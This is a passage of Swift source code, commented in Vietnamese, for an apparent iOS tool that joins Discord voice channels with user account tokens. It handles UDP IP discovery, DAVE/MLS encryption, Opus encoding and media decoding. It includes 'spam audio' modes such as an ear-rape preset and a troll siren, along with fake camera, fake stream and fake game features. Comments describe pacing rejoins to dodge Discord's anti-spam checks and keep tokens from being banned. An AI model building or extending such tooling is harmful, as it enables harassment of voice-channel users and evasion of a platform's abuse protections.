    /// IP Discovery (Discord Voice UDP Protocol RFC - Hỗ trợ retry 3 lần + Dual-Stack IPv4/IPv6 NAT64)
    func discoverIP(ssrc: UInt32) -> (ip: String, port: UInt16)? {
        lock.lock()
        let fd = sockfd
        guard fd >= 0, var storage = serverAddrStorage, serverAddrLen > 0 else {
            lock.unlock()
            return nil
        }
        let addrLen = serverAddrLen
        lock.unlock()

        var packet = [UInt8](repeating: 0, count: 74)
        packet[0] = 0x00
        packet[1] = 0x01
        packet[2] = 0x00
        packet[3] = 0x46
        packet[4] = UInt8((ssrc >> 24) & 0xFF)
        packet[5] = UInt8((ssrc >> 16) & 0xFF)
        packet[6] = UInt8((ssrc >> 8) & 0xFF)
        packet[7] = UInt8(ssrc & 0xFF)

        var tv = timeval(tv_sec: 1, tv_usec: 0)
        setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, socklen_t(MemoryLayout<timeval>.size))

        for _ in 0..<3 {
            let sent = withUnsafePointer(to: &storage) { ptr -> Int in
                ptr.withMemoryRebound(to: sockaddr.self, capacity: 1) { sa in
                    packet.withUnsafeBufferPointer { buf in
                        Darwin.sendto(fd, buf.baseAddress, 74, 0, sa, addrLen)
                    }
                }
            }
            guard sent == 74 else { continue }

            var response = [UInt8](repeating: 0, count: 74)
            var fromAddr = sockaddr_storage()
            var fromLen = socklen_t(MemoryLayout<sockaddr_storage>.size)

            let recvd = withUnsafeMutablePointer(to: &fromAddr) { ptr -> Int in
                ptr.withMemoryRebound(to: sockaddr.self, capacity: 1) { sa in
                    response.withUnsafeMutableBufferPointer { buf in
                        Darwin.recvfrom(fd, buf.baseAddress, 74, 0, sa, &fromLen)
                    }
                }
            }
            if recvd >= 74 {
                var ipBytes = [UInt8]()
                for i in 8..<72 {
                    if response[i] == 0 { break }
                    ipBytes.append(response[i])
                }
                if let myIP = String(bytes: ipBytes, encoding: .utf8), !myIP.isEmpty {
                    let myPort = (UInt16(response[72]) << 8) | UInt16(response[73])
                    return (myIP, myPort)
                }
            }
        }
        return nil
    }

    func sendPacket(_ data: Data) {
        lock.lock()
        let fd = sockfd
        guard fd >= 0, var storage = serverAddrStorage, serverAddrLen > 0 else {
            lock.unlock()
            return
        }
        let addrLen = serverAddrLen
        lock.unlock()
        _ = withUnsafePointer(to: &storage) { ptr -> Int in
            ptr.withMemoryRebound(to: sockaddr.self, capacity: 1) { sa in
                data.withUnsafeBytes { raw in
                    Darwin.sendto(fd, raw.baseAddress, data.count, 0, sa, addrLen)
                }
            }
        }
    }

    func close() {
        lock.lock()
        let fd = sockfd
        sockfd = -1
        serverAddrStorage = nil
        serverAddrLen = 0
        isConnected = false
        lock.unlock()
        if fd >= 0 {
            Darwin.close(fd)
        }
    }

    deinit {
        close()
    }
}

// MARK: - DAVE FFI BUFFER HELPER & E2EE SESSION (DISCORD DAVE / MLS PROTOCOL)
private func consumeDaveBuffer(_ buf: DaveByteBuffer) -> Data? {
    defer { dave_buffer_free(buf) }
    guard let ptr = buf.ptr, buf.len > 0 else { return nil }
    return Data(bytes: ptr, count: buf.len)
}

final class DaveE2EESession {
    private let lock = NSLock()
    private var handle: OpaquePointer?
    private(set) var protocolVersion: UInt16 = 0
    private let userId: UInt64
    private let channelId: UInt64
    private var pendingTransitions: [UInt16: UInt16] = [:]
    private var pendingExternalSender: Data?
    private var downgraded: Bool = false

    static var maxProtocolVersion: Int {
        Int(dave_max_protocol_version())
    }

    init(protocolVersion: UInt16, userId: UInt64, channelId: UInt64) {
        self.protocolVersion = protocolVersion
        self.userId = userId
        self.channelId = channelId
        self.downgraded = (protocolVersion == 0)
    }

    deinit {
        destroy()
    }

    func destroy() {
        lock.lock()
        defer { lock.unlock() }
        if let h = handle {
            dave_session_free(h)
            handle = nil
        }
        pendingTransitions.removeAll()
        pendingExternalSender = nil
    }

    /// Khởi tạo hoặc tái khởi tạo phiên MLS. Trả về KeyPackage (gửi binary Op 26) nếu protocolVersion > 0.
    func reinit(protocolVersion newVersion: UInt16? = nil) -> Data? {
        lock.lock()
        defer { lock.unlock() }
        if let nv = newVersion {
            self.protocolVersion = nv
        }
        if self.protocolVersion > 0 {
            if let h = handle {
                _ = dave_session_reinit(h, self.protocolVersion, userId, channelId)
            } else {
                handle = dave_session_new(self.protocolVersion, userId, channelId)
            }
            guard let h = handle else { return nil }
            if let ext = pendingExternalSender {
                _ = ext.withUnsafeBytes { raw -> Bool in
                    guard let ptr = raw.bindMemory(to: UInt8.self).baseAddress else { return false }
                    return dave_session_set_external_sender(h, ptr, ext.count)
                }
                pendingExternalSender = nil
            }
            if downgraded {
                dave_session_set_passthrough_mode(h, true, 10)
            }
            return consumeDaveBuffer(dave_session_create_key_package(h))
        } else {
            if let h = handle {
                _ = dave_session_reset(h)
                dave_session_set_passthrough_mode(h, true, 10)
            }
            return nil
        }
    }

    func setExternalSender(_ data: Data) -> Bool {
        lock.lock()
        defer { lock.unlock() }
        guard !data.isEmpty else { return false }
        guard let h = handle else {
            // Lưu tạm nếu Op 25 đến trước khi nâng cấp từ DAVE v0 -> v1
            pendingExternalSender = data
            return true
        }
        return data.withUnsafeBytes { raw in
            guard let ptr = raw.bindMemory(to: UInt8.self).baseAddress else { return false }
            return dave_session_set_external_sender(h, ptr, data.count)
        }
    }

    /// Xử lý Binary Op 27 (MLS Proposals). Trả về (ok, commitWelcomeData?).
    func processProposals(payload: Data) -> (ok: Bool, commitWelcome: Data?) {
        lock.lock()
        defer { lock.unlock() }
        guard let h = handle, payload.count >= 2 else { return (false, nil) }
        let opType = payload[payload.startIndex]
        let propSlice = Data(payload.dropFirst(1))
        var outBuf = DaveByteBuffer(ptr: nil, len: 0, cap: 0)
        let ok = propSlice.withUnsafeBytes { raw -> Bool in
            guard let ptr = raw.bindMemory(to: UInt8.self).baseAddress else { return false }
            return dave_session_process_proposals(h, opType, ptr, propSlice.count, nil, 0, &outBuf)
        }
        let cw = consumeDaveBuffer(outBuf)
        return (ok, cw)
    }

    /// Xử lý Binary Op 29 (MLS Announce Commit Transition).
    /// Trả về (transitionId, result: 1=processed, 0=ignored, -1=error).
    func processCommit(payload: Data) -> (transitionId: UInt16, result: Int32) {
        lock.lock()
        defer { lock.unlock() }
        guard let h = handle, payload.count > 2 else { return (0, -1) }
        let b = payload.startIndex
        let tid = (UInt16(payload[b]) << 8) | UInt16(payload[b + 1])
        let commitData = Data(payload.dropFirst(2))
        let res = commitData.withUnsafeBytes { raw -> Int32 in
            guard let ptr = raw.bindMemory(to: UInt8.self).baseAddress else { return -1 }
            return dave_session_process_commit(h, ptr, commitData.count)
        }
        if res == 1 {
            let curVer = dave_session_protocol_version(h)
            let prepOk = dave_session_prepare_transition(h, tid, curVer)
            if !prepOk { return (tid, -1) }
            if tid == 0 {
                // Transition 0 được thực thi ngay lập tức trong davey -> bắt buộc cập nhật protocolVersion & tắt cờ downgraded!
                self.protocolVersion = curVer
                if curVer == 0 {
                    self.downgraded = true
                } else {
                    if self.downgraded {
                        self.downgraded = false
                        dave_session_set_passthrough_mode(h, false, 10)
                    }
                }
            } else {
                pendingTransitions[tid] = curVer
            }
        }
        return (tid, res)
    }

    /// Xử lý Binary Op 30 (MLS Welcome).
    func processWelcome(payload: Data) -> (transitionId: UInt16, ok: Bool) {
        lock.lock()
        defer { lock.unlock() }
        guard let h = handle, payload.count > 2 else { return (0, false) }
        let b = payload.startIndex
        let tid = (UInt16(payload[b]) << 8) | UInt16(payload[b + 1])
        let welcomeData = Data(payload.dropFirst(2))
        let ok = welcomeData.withUnsafeBytes { raw -> Bool in
            guard let ptr = raw.bindMemory(to: UInt8.self).baseAddress else { return false }
            return dave_session_process_welcome(h, ptr, welcomeData.count, nil, 0)
        }
        if ok {
            let curVer = dave_session_protocol_version(h)
            let prepOk = dave_session_prepare_transition(h, tid, curVer)
            if !prepOk { return (tid, false) }
            if tid == 0 {
                // Transition 0 kích hoạt ngay bộ mã hóa DAVE v1 -> gỡ cờ downgraded để gửi đúng khung mã hóa E2EE!
                self.protocolVersion = curVer
                if curVer == 0 {
                    self.downgraded = true
                } else {
                    if self.downgraded {
                        self.downgraded = false
                        dave_session_set_passthrough_mode(h, false, 10)
                    }
                }
            } else {
                pendingTransitions[tid] = curVer
            }
        }
        return (tid, ok)
    }

    /// Xử lý JSON Op 21 (DAVE Prepare Transition). Trả về true nếu cần gửi JSON Op 23 (Transition Ready).
    func prepareTransition(transitionId: UInt16, protocolVersion newVer: UInt16) -> Bool {
        lock.lock()
        defer { lock.unlock() }
        pendingTransitions[transitionId] = newVer
        if let h = handle {
            _ = dave_session_prepare_transition(h, transitionId, newVer)
        }
        if transitionId == 0 {
            executeTransitionLocked(transitionId: 0)
            return false
        } else {
            if newVer == 0, let h = handle {
                dave_session_set_passthrough_mode(h, true, 24)
            }
            return true
        }
    }

    /// Xử lý JSON Op 22 (DAVE Execute Transition).
    @discardableResult
    func executeTransition(transitionId: UInt16) -> Bool {
        lock.lock()
        defer { lock.unlock() }
        return executeTransitionLocked(transitionId: transitionId)
    }

    @discardableResult
    private func executeTransitionLocked(transitionId: UInt16) -> Bool {
        guard let newVer = pendingTransitions.removeValue(forKey: transitionId) else {
            return false
        }
        if transitionId != 0, let h = handle {
            _ = dave_session_execute_transition(h, transitionId)
        }
        self.protocolVersion = newVer
        if newVer == 0 {
            self.downgraded = true
        } else {
            if self.downgraded {
                self.downgraded = false
                if let h = handle {
                    dave_session_set_passthrough_mode(h, false, 10)
                }
            }
        }
        return true
    }

    var isEncryptionRequired: Bool {
        lock.lock()
        defer { lock.unlock() }
        return protocolVersion > 0 && !downgraded
    }

    var canEncrypt: Bool {
        lock.lock()
        defer { lock.unlock() }
        guard protocolVersion > 0 && !downgraded, let h = handle else { return false }
        return dave_session_can_encrypt(h)
    }

    /// Mã hóa E2EE khung âm thanh Opus.
    func encryptOpus(_ opus: Data) -> Data? {
        if opus.count == 3 {
            let b = opus.startIndex
            if opus[b] == 0xF8 && opus[b + 1] == 0xFF && opus[b + 2] == 0xFE {
                return opus
            }
        }
        lock.lock()
        defer { lock.unlock() }
        if protocolVersion == 0 || downgraded {
            return opus
        }
        guard let h = handle, dave_session_can_encrypt(h) else {
            return nil
        }
        let buf = opus.withUnsafeBytes { raw -> DaveByteBuffer in
            guard let ptr = raw.bindMemory(to: UInt8.self).baseAddress else {
                return DaveByteBuffer(ptr: nil, len: 0, cap: 0)
            }
            return dave_session_encrypt_opus(h, ptr, opus.count)
        }
        return consumeDaveBuffer(buf)
    }

    /// Mã hóa E2EE khung video H.264 Annex-B (dùng cho Fake Cam & Go Live Stream).
    func encryptVideoH264(_ annexB: Data) -> Data? {
        guard !annexB.isEmpty else { return nil }
        lock.lock()
        defer { lock.unlock() }
        if protocolVersion == 0 || downgraded {
            return annexB
        }
        guard let h = handle, dave_session_can_encrypt(h) else {
            return nil
        }
        let buf = annexB.withUnsafeBytes { raw -> DaveByteBuffer in
            guard let ptr = raw.bindMemory(to: UInt8.self).baseAddress else {
                return DaveByteBuffer(ptr: nil, len: 0, cap: 0)
            }
            return dave_session_encrypt_video_h264(h, ptr, annexB.count)
        }
        return consumeDaveBuffer(buf)
    }
}

// MARK: - NATIVE OPUS AUDIO ENCODER (XIPH OPUS RUST CORE - 48kHz STEREO RFC 6716)
final class NativeOpusEncoder {
    private var handle: OpaquePointer?

    init?(sampleRate: Int32 = 48000, channels: Int32 = 2, bitRate: Int32 = 128000) {
        guard let h = dave_opus_encoder_new(sampleRate, channels, bitRate) else {
            return nil
        }
        self.handle = h
    }

    deinit {
        if let h = handle {
            dave_opus_encoder_free(h)
            handle = nil
        }
    }

    /// Mã hóa 960 frame Float32 Stereo (20ms ở 48kHz) thành 1 gói tin Opus chuẩn RFC 6716
    func encode(leftChannel: [Float], rightChannel: [Float]) -> Data? {
        guard let h = handle else { return nil }
        guard leftChannel.count >= 960, rightChannel.count >= 960 else { return nil }

        let buf = leftChannel.withUnsafeBufferPointer { lPtr in
            rightChannel.withUnsafeBufferPointer { rPtr in
                dave_opus_encoder_encode_float(h, lPtr.baseAddress, rPtr.baseAddress, 960)
            }
        }
        return consumeDaveBuffer(buf)
    }
}

// MARK: - AUDIO TRACK DECODER (Giải mã mp3, wav, m4a, flac & cả video mp4/mov sang 48kHz Float32 Stereo bất biến)
final class AudioTrackDecoder {
    let leftSamples: [Float]
    let rightSamples: [Float]
    let durationSeconds: Double
    var totalFrames: Int {
        return leftSamples.count / 960
    }

    init?(url: URL) {
        let accessed = url.startAccessingSecurityScopedResource()
        defer {
            if accessed { url.stopAccessingSecurityScopedResource() }
        }

        if let decoded = AudioTrackDecoder.decodeViaAudioFile(url: url) ?? AudioTrackDecoder.decodeViaAssetReader(url: url) {
            self.leftSamples = decoded.left
            self.rightSamples = decoded.right
            self.durationSeconds = Double(decoded.left.count) / 48000.0
        } else {
            return nil
        }
    }

    private static func decodeViaAudioFile(url: URL) -> (left: [Float], right: [Float])? {
        guard let audioFile = try? AVAudioFile(forReading: url) else { return nil }
        let processingFormat = audioFile.processingFormat
        let fileLength = audioFile.length
        guard fileLength > 0, processingFormat.sampleRate > 0 else { return nil }

        guard let targetFormat = AVAudioFormat(
            commonFormat: .pcmFormatFloat32,
            sampleRate: 48000.0,
            channels: 2,
            interleaved: false
        ) else { return nil }

        guard let converter = AVAudioConverter(from: processingFormat, to: targetFormat) else { return nil }
        if processingFormat.channelCount == 1 {
            converter.channelMap = [0, 0]
        }

        let readCapacity: AVAudioFrameCount = 8192
        let ratio = 48000.0 / max(1.0, processingFormat.sampleRate)
        let outCapacity: AVAudioFrameCount = AVAudioFrameCount(ceil(Double(readCapacity) * ratio)) + 2048

        guard let inputBuffer = AVAudioPCMBuffer(pcmFormat: processingFormat, frameCapacity: readCapacity),
              let outputBuffer = AVAudioPCMBuffer(pcmFormat: targetFormat, frameCapacity: outCapacity) else { return nil }

        audioFile.framePosition = 0
        let estimatedOutSamples = Int(ceil(Double(fileLength) * ratio)) + 4096
        var allL: [Float] = []
        var allR: [Float] = []
        allL.reserveCapacity(estimatedOutSamples)
        allR.reserveCapacity(estimatedOutSamples)

        var reachedEOF = false
        let inputBlock: AVAudioConverterInputBlock = { _, outStatus in
            if reachedEOF {
                outStatus.pointee = .endOfStream
                return nil
            }
            do {
                inputBuffer.frameLength = 0
                try audioFile.read(into: inputBuffer)
                if inputBuffer.frameLength == 0 {
                    reachedEOF = true
                    outStatus.pointee = .endOfStream
                    return nil
                }
                outStatus.pointee = .haveData
                return inputBuffer
            } catch {
                reachedEOF = true
                outStatus.pointee = .endOfStream
                return nil
            }
        }

        while true {
            var error: NSError?
            outputBuffer.frameLength = outCapacity
            let status = converter.convert(to: outputBuffer, error: &error, withInputFrom: inputBlock)
            if status == .error || error != nil { break }

            let count = Int(outputBuffer.frameLength)
            if count > 0, let ch = outputBuffer.floatChannelData {
                allL.append(contentsOf: UnsafeBufferPointer(start: ch[0], count: count))
                allR.append(contentsOf: UnsafeBufferPointer(start: ch[1], count: count))
            }
            if status == .endOfStream || (status == .inputRanDry && reachedEOF) { break }
        }

        guard allL.count >= 960 else { return nil }
        return (allL, allR)
    }

    /// Giải mã âm thanh trực tiếp từ file Video (.mp4 / .mov) chọn từ App Ảnh iPhone
    private static func decodeViaAssetReader(url: URL) -> (left: [Float], right: [Float])? {
        let asset = AVURLAsset(url: url)
        guard let track = asset.tracks(withMediaType: .audio).first,
              let reader = try? AVAssetReader(asset: asset) else { return nil }

        let settings: [String: Any] = [
            AVFormatIDKey: kAudioFormatLinearPCM,
            AVSampleRateKey: 48000.0,
            AVNumberOfChannelsKey: 2,
            AVLinearPCMBitDepthKey: 32,
            AVLinearPCMIsFloatKey: true,
            AVLinearPCMIsBigEndianKey: false,
            AVLinearPCMIsNonInterleaved: false
        ]
        let output = AVAssetReaderTrackOutput(track: track, outputSettings: settings)
        output.alwaysCopiesSampleData = false
        guard reader.canAdd(output) else { return nil }
        reader.add(output)
        guard reader.startReading() else { return nil }

        var allL: [Float] = []
        var allR: [Float] = []
        while reader.status == .reading, let sb = output.copyNextSampleBuffer() {
            guard let block = CMSampleBufferGetDataBuffer(sb) else { continue }
            var length = 0
            var dataPtr: UnsafeMutablePointer<Int8>?
            if CMBlockBufferGetDataPointer(block, atOffset: 0, lengthAtOffsetOut: nil, totalLengthOut: &length, dataPointerOut: &dataPtr) == kCMBlockBufferNoErr,
               let rawPtr = dataPtr, length >= 8 {
                let floatCount = length / MemoryLayout<Float>.size
                let stereoPairs = floatCount / 2
                rawPtr.withMemoryRebound(to: Float.self, capacity: floatCount) { fPtr in
                    allL.reserveCapacity(allL.count + stereoPairs)
                    allR.reserveCapacity(allR.count + stereoPairs)
                    for i in 0..<stereoPairs {
                        allL.append(fPtr[i * 2])
                        allR.append(fPtr[i * 2 + 1])
                    }
                }
            }
        }
        guard allL.count >= 960 else { return nil }
        return (allL, allR)
    }

    init(left: [Float], right: [Float], durationSeconds: Double) {
        self.leftSamples = left
        self.rightSamples = right
        self.durationSeconds = durationSeconds
    }
}

// MARK: - SPAM AUDIO MODES & PRESETS
enum SpamAudioFX: String, CaseIterable, Identifiable {
    case normal = "Bình Thường"
    case bassBoost = "Bass Boosted"
    case nightcore = "Nightcore (1.25x)"
    case slowed = "Slowed Reverb (0.85x)"
    case earrape = "Earrape Cực Đại"

    var id: String { rawValue }

    var icon: String {
        switch self {
        case .normal: return "music.note"
        case .bassBoost: return "speaker.wave.3.fill"
        case .nightcore: return "hare.fill"
        case .slowed: return "tortoise.fill"
        case .earrape: return "flame.fill"
        }
    }
}

enum MusicPreset: String, CaseIterable, Identifiable {
    case djVinahouse = "DJ Vinahouse Remix"
    case bassBoost = "Bass Boosted Trap"
    case loFi = "Lo-Fi Beats Chill"
    case trollSiren = "Còi Báo Động Troll"
    case whiteNoise = "Âm Thanh Ảo / Noise"

    var id: String { rawValue }

    var icon: String {
        switch self {
        case .djVinahouse: return "bolt.fill"
        case .bassBoost: return "speaker.wave.3.fill"
        case .loFi: return "headphones"
        case .trollSiren: return "exclamationmark.triangle.fill"
        case .whiteNoise: return "waveform"
        }
    }

    var color: Color {
        switch self {
        case .djVinahouse: return .purple
        case .bassBoost: return .red
        case .loFi: return .blue
        case .trollSiren: return .orange
        case .whiteNoise: return .teal
        }
    }
}

// MARK: - PLAYLIST ITEM & LOOP MODE
struct PlaylistItem: Identifiable, Equatable {
    let id: UUID
    var title: String
    var url: URL?
    var durationSeconds: Double
    var isPreset: Bool
    var preset: MusicPreset?

    var durationFormatted: String {
        guard durationSeconds > 0 else { return "--:--" }
        let s = Int(durationSeconds)
        return String(format: "%02d:%02d", s / 60, s % 60)
    }

    static func == (lhs: PlaylistItem, rhs: PlaylistItem) -> Bool {
        lhs.id == rhs.id
    }
}

enum PlaylistLoopMode: String, CaseIterable, Identifiable {
    case loopAll = "Lặp Danh Sách"
    case loopOne = "Lặp 1 Bài"
    case shuffle = "Ngẫu Nhiên"

    var id: String { rawValue }

    var icon: String {
        switch self {
        case .loopAll: return "repeat"
        case .loopOne: return "repeat.1"
        case .shuffle: return "shuffle"
        }
    }
}

// MARK: - VOICE GATEWAY SESSION (DISCORD GATEWAY + VOICE WEBSOCKET + UDP RTP)
final class VoiceGatewaySession: NSObject, Identifiable, ObservableObject, URLSessionWebSocketDelegate {
    let id: UUID
    let token: String
    var userId: String
    let username: String
    let avatarURL: URL?

    @Published var isConnected = false
    @Published var isJoined = false
    @Published var isSpeaking = false
    @Published var isVoiceUDPReady = false
    @Published var isFakeCamActive = false
    @Published var isGoLiveActive = false
    @Published var isFakeGameActive = false
    @Published var premiumType: Int = 0
    @Published var streamProfile: DiscordStreamProfile = DiscordStreamProfile.forPremiumType(0)
    @Published var pingMs: Int = 0
    @Published var lastLog = ""
    private var customGameActivity: [String: Any]? = nil

    private var wsTask: URLSessionWebSocketTask?
    private var voiceWs: DiscordVoiceWebSocket?
    private var gatewaySession: URLSession?
    private var heartbeatTask: Task<Void, Never>?
    private var voiceHeartbeatTask: Task<Void, Never>?
    private var udpKeepAliveTask: Task<Void, Never>?
    private var listenTask: Task<Void, Never>?
    private var voiceListenTask: Task<Void, Never>?
    private var voiceEndpointRetryCount = 0

    private var currentGuildId: String?
    private var currentChannelId: String?
    private var selfMute = false
    private var selfDeaf = false
    private var selfVideo = false
    var enableVideoCapabilities = false

    private var gatewaySeq: Int?
    private var gatewaySessionId: String?
    private var voiceSessionId: String?
    private var voiceToken: String?
    private var voiceEndpoint: String?
    private var ssrc: Int = 0
    private var videoSsrc: Int = 0
    private var rtxSsrc: Int = 0
    private var secretKey: Data?
    private var encryptionMode: String = ""
    private var useXChaCha20Mode: Bool = false
    private var voiceSeq: Int = -1
    let scope: FeatureScope
    private var daveSession: DaveE2EESession?
    private var pendingExternalSenderData: Data?
    private var hasLoggedAudioStart = false
    private var hasLoggedDaveReady = false
    private var hasLoggedCamVideoStart = false
    private var hasLoggedCamDaveErr = false
    private var hasSentVoiceIdentify = false
    private var hasSentSelectProtocol = false
    private let packetLock = NSLock()

    // Fake Cam + Go Live Stream state
    private let camVideoPacketizer = DiscordRtpVideoPacketizer()
    private var webrtcClient: DiscordWebRtcClient?
    private var webrtcMonitorTask: Task<Void, Never>?
    private var desiredFakeCamProfile: DiscordStreamProfile?
    private var desiredGoLiveProfile: DiscordStreamProfile?
    private var streamSession: DiscordStreamMediaSession?
    private var pendingStreamServerId: String?
    private var pendingStreamKey: String?
    private var pendingStreamEndpoint: String?
    private var pendingStreamToken: String?

    private var isVoiceConnecting = false
    private var isManuallyStopped = false
    private(set) var isFatalAuthRejected = false
    private var gatewayReconnectTask: Task<Void, Never>?
    private var voiceReconnectTask: Task<Void, Never>?
    private var voiceJoinDelayTask: Task<Void, Never>?
    private var voiceRejoinAttemptCount: Int = 0
    private var activeVoiceToken: String?
    private var activeVoiceSessionId: String?

    private let udpClient = DiscordVoiceUDPClient()
    private let transportNonce = TransportNonceBox()
    private var rtpSequence: UInt16 = UInt16.random(in: 0...65535)
    private var rtpTimestamp: UInt32 = UInt32.random(in: 0...4000000)
    private var udpKeepAliveCounter: UInt32 = 0

    var onLog: ((String) -> Void)?
    var onResolvedGuildId: ((String) -> Void)?
    var onVoiceUDPReady: (() -> Void)?
    var onGoLiveReady: (() -> Void)?
    var onRequestCamKeyFrame: (() -> Void)?
    var onRequestGoLiveKeyFrame: (() -> Void)?

    init(tokenInfo: TokenInfo, scope: FeatureScope = .voice) {
        self.scope = scope
        self.id = tokenInfo.id
        let cleanTok = sanitizeDiscordToken(tokenInfo.token)
        self.token = cleanTok
        var uid = tokenInfo.userId
        if (uid.isEmpty || uid == "0"), let ext = extractUserId(from: cleanTok) {
            uid = ext
        }
        self.userId = uid
        self.username = tokenInfo.username
        self.avatarURL = tokenInfo.avatarURL
        super.init()
    }

    func start(guildId: String, channelId: String, mute: Bool, deaf: Bool, video: Bool, enableVideo: Bool = false) {
        packetLock.lock()
        self.isManuallyStopped = false
        self.isFatalAuthRejected = false
        packetLock.unlock()
        self.gatewayReconnectTask?.cancel()
        self.gatewayReconnectTask = nil
        self.voiceReconnectTask?.cancel()
        self.voiceReconnectTask = nil
        self.voiceJoinDelayTask?.cancel()
        self.voiceJoinDelayTask = nil
        self.voiceRejoinAttemptCount = 0
        self.currentGuildId = guildId.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty ? nil : guildId
        self.currentChannelId = channelId
        self.selfMute = mute
        self.selfDeaf = deaf
        self.selfVideo = video
        self.enableVideoCapabilities = enableVideo
        self.gatewaySeq = nil
        self.gatewaySessionId = nil
        self.voiceSessionId = nil
        self.voiceToken = nil
        self.voiceEndpoint = nil
        self.activeVoiceToken = nil
        self.activeVoiceSessionId = nil
        self.isVoiceConnecting = false
        self.hasSentVoiceIdentify = false
        self.hasSentSelectProtocol = false
        self.hasLoggedCamVideoStart = false
        self.pendingStreamServerId = nil
        self.pendingStreamKey = nil
        self.pendingStreamEndpoint = nil
        self.pendingStreamToken = nil

        connectGateway()
    }

    private func log(_ msg: String) {
        let full = "[\(username)] \(msg)"
        DispatchQueue.main.async { [weak self] in
            self?.lastLog = msg
            self?.onLog?(full)
        }
    }

    private func scheduleMainGatewayReconnect(delaySec: Double = 3.5) {
        guard !isManuallyStopped && !isFatalAuthRejected else { return }
        gatewayReconnectTask?.cancel()
        voiceJoinDelayTask?.cancel()
        voiceJoinDelayTask = nil
        gatewayReconnectTask = Task { [weak self] in
            try? await Task.sleep(nanoseconds: UInt64(max(2.0, delaySec) * 1_000_000_000))
            guard let self = self, !Task.isCancelled, !self.isManuallyStopped, !self.isFatalAuthRejected else { return }
            if !RemoteFeatureVault.shared.hasValidPermit(for: self.scope) {
                _ = await LicenseManager.shared.authorizeFeature(self.scope)
            }
            guard !self.isManuallyStopped && !self.isFatalAuthRejected else { return }
            self.voiceSessionId = nil
            self.voiceToken = nil
            self.voiceEndpoint = nil
            self.activeVoiceToken = nil
            self.activeVoiceSessionId = nil
            self.isVoiceConnecting = false
            self.hasSentVoiceIdentify = false
            self.hasSentSelectProtocol = false
            self.connectGateway()
        }
    }

    private func sendVoiceLeaveOnly() {
        guard let ws = wsTask, let gid = currentGuildId, !gid.isEmpty else { return }
        let payload: [String: Any] = [
            "op": 4,
            "d": [
                "guild_id": gid,
                "channel_id": NSNull(),
                "self_mute": false,
                "self_deaf": false,
                "self_video": false
            ]
        ]
        if let data = try? JSONSerialization.data(withJSONObject: payload),
           let str = String(data: data, encoding: .utf8) {
            Task { try? await ws.send(.string(str)) }
        }
    }

    private func scheduleVoiceChannelRejoin(delaySec: Double = 3.0, forceFreshVoiceServer: Bool = false) {
        guard !isManuallyStopped && !isFatalAuthRejected else { return }
        voiceRejoinAttemptCount += 1
        if voiceRejoinAttemptCount > 5 {
            log("⚠️ Tạm dừng tự vào lại Voice sau 5 lần liên tiếp để bảo vệ Token không bị khóa.")
            return
        }
        let backoffTable: [Double] = [3.0, 6.0, 12.0, 20.0, 30.0]
        let backoffSec = backoffTable[min(voiceRejoinAttemptCount - 1, backoffTable.count - 1)]
        let effDelay = max(delaySec, backoffSec) + Double.random(in: 0.4...1.2)

        voiceReconnectTask?.cancel()
        voiceReconnectTask = Task { [weak self] in
            try? await Task.sleep(nanoseconds: UInt64(effDelay * 1_000_000_000))
            guard let self = self, !Task.isCancelled, !self.isManuallyStopped, !self.isFatalAuthRejected else { return }
            if !RemoteFeatureVault.shared.hasValidPermit(for: self.scope) {
                _ = await LicenseManager.shared.authorizeFeature(self.scope)
            }
            guard !self.isManuallyStopped && !self.isFatalAuthRejected else { return }
            self.activeVoiceToken = nil
            self.activeVoiceSessionId = nil
            self.hasSentVoiceIdentify = false
            self.hasSentSelectProtocol = false

            if !forceFreshVoiceServer && self.voiceEndpointRetryCount < 1,
               let ep = self.voiceEndpoint, !ep.isEmpty,
               let vtok = self.voiceToken, !vtok.isEmpty,
               let sid = self.voiceSessionId, !sid.isEmpty {
                self.voiceEndpointRetryCount += 1
                self.tryConnectVoiceGateway()
                return
            }

            if self.wsTask != nil && self.isConnected {
                // Giãn nhịp rời -> vào lại an toàn (1.5-2.2s) để không kích hoạt chống spam Op 4 của Discord!
                self.voiceEndpointRetryCount = 0
                self.voiceToken = nil
                self.voiceEndpoint = nil
                self.sendVoiceLeaveOnly()
                let pauseNs = UInt64(Double.random(in: 1.5...2.2) * 1_000_000_000)
                try? await Task.sleep(nanoseconds: pauseNs)
                guard !Task.isCancelled, !self.isManuallyStopped, !self.isFatalAuthRejected else { return }
                self.sendVoiceStateUpdate()
            } else {
                self.scheduleMainGatewayReconnect(delaySec: 3.5)
            }
        }
    }

    private func connectGateway() {
        guard !isManuallyStopped && !isFatalAuthRejected else { return }
        guard SecurityGuard.shared.verifyExecutionPermit(),
              let url = RemoteFeatureVault.shared.gatewayURL(scope: scope) else {
            log("Đang làm mới cấu hình Gateway từ máy chủ...")
            scheduleMainGatewayReconnect(delaySec: 2.5)
            return
        }

        wsTask?.cancel(with: .goingAway, reason: nil)
        listenTask?.cancel()
        heartbeatTask?.cancel()
        voiceJoinDelayTask?.cancel()
        voiceJoinDelayTask = nil
        gatewaySession?.invalidateAndCancel()

        // Dùng WebSocket URLSession chia sẻ cookie jar nội bộ cô lập riêng cho từng Token (giữ cookie __dcfduid/__sdcfduid từ REST mà không bao giờ trộn giữa các tài khoản)
        let session = DiscordTokenSessionPool.shared.makeWebSocketSession(for: token, delegate: self)
        self.gatewaySession = session

        var gwReq = URLRequest(url: url)
        gwReq.timeoutInterval = 30
        gwReq.assumesHTTP3Capable = false
        for (k, v) in RemoteFeatureVault.shared.webSocketHandshakeHeaders(scope: scope) {
            gwReq.setValue(v, forHTTPHeaderField: k)
        }
        DiscordTokenSessionPool.shared.applyCookies(to: &gwReq, for: token)
        let ws = session.webSocketTask(with: gwReq)
        // Cố định buffer để tránh lỗi "Message too long" khi tài khoản có nhiều server
        ws.maximumMessageSize = 64 * 1024 * 1024
        self.wsTask = ws
        ws.resume()

        listenTask = Task { [weak self] in
            guard let self = self else { return }
            do {
                while !Task.isCancelled && !self.isManuallyStopped {
                    let message = try await ws.receive()
                    switch message {
                    case .string(let text):
                        await self.handleGatewayMessage(text)
                    case .data(let data):
                        if let text = String(data: data, encoding: .utf8) {
                            await self.handleGatewayMessage(text)
                        }
                    @unknown default:
                        break
                    }
                }
            } catch {
                let closeCode = ws.closeCode.rawValue
                if closeCode == 4004 || (4010...4014).contains(closeCode) {
                    self.handleFatalGatewayClose(code: closeCode)
                    return
                }
                // Chờ nhẹ 120ms để delegate didCloseWith kịp cập nhật mã đóng (VD: 4004) trước khi quyết định nối lại
                try? await Task.sleep(nanoseconds: 120_000_000)
                let postCloseCode = ws.closeCode.rawValue
